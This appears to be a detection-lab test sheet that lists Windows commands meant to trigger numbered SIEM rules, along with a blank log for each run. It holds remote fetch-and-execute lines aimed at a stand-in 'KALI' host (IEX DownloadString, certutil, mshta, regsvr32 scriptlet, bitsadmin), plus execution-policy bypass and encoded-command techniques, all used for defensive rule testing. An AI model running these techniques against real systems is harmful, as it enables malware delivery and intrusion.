# Test commands

Run on the **lab Windows VM only**, from a snapshot. Every command downloads or runs a harmless file from the Kali web server (`KALI` = its IP address). Nothing here is malware; the commands reproduce the *behaviour* the rules look for.

| Rule | Technique | Command |
|---|---|---|
| 100100 | Encoded command | `$c=[Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes('Write-Output lab-test')); powershell.exe -NoProfile -EncodedCommand $c` |
| 100101 | Download cradle | `powershell.exe -Command "Invoke-WebRequest -Uri http://KALI:8080/test.txt -OutFile $env:TEMP\test.txt"` |
| 100102 | Hidden + bypass | `powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -Command "Write-Output lab-test"` |
| 100103 | Download and execute in memory | `IEX (New-Object Net.WebClient).DownloadString('http://KALI:8080/hello.ps1')` where `hello.ps1` contains `Write-Output 'lab-test'` |
| 100110 | AMSI bypass string | `Write-Output 'AmsiUtils lab-test'` (the string is logged in Event 4104; it does not disable AMSI) |
| 100120 | certutil download | `certutil.exe -urlcache -split -f http://KALI:8080/test.txt %TEMP%\test.txt` |
| 100121 | certutil decode | `certutil.exe -encode %TEMP%\test.txt %TEMP%\test.b64` then `certutil.exe -decode %TEMP%\test.b64 %TEMP%\out.txt` |
| 100130 | mshta | `mshta.exe http://KALI:8080/hello.hta` where `hello.hta` shows a message box |
| 100131 | regsvr32 | `regsvr32.exe /s /n /u /i:http://KALI:8080/hello.sct scrobj.dll` where `hello.sct` runs `calc.exe` |
| 100132 | rundll32 | Copy a harmless lab DLL to `%TEMP%` and run `rundll32.exe %TEMP%\lab.dll,EntryPoint` |
| 100133 | bitsadmin | `bitsadmin /transfer labjob /download /priority normal http://KALI:8080/test.txt %TEMP%\bits.txt` |
| 100140 | Office child process | Open a lab Word document whose macro runs `cmd.exe /c echo lab-test` |
| 100190 | Correlation | Run any three of the above within 10 minutes |

The same techniques can be run with [Atomic Red Team](https://github.com/redcanaryco/invoke-atomicredteam) (`Invoke-AtomicTest T1059.001`, `T1105`, `T1218.005`, `T1218.010`, `T1197` and so on) for broader variations.

## Record each run

| Date | Rule | Command run | Alert fired? | Level | Notes |
|---|---|---|---|---|---|
| | | | | | |
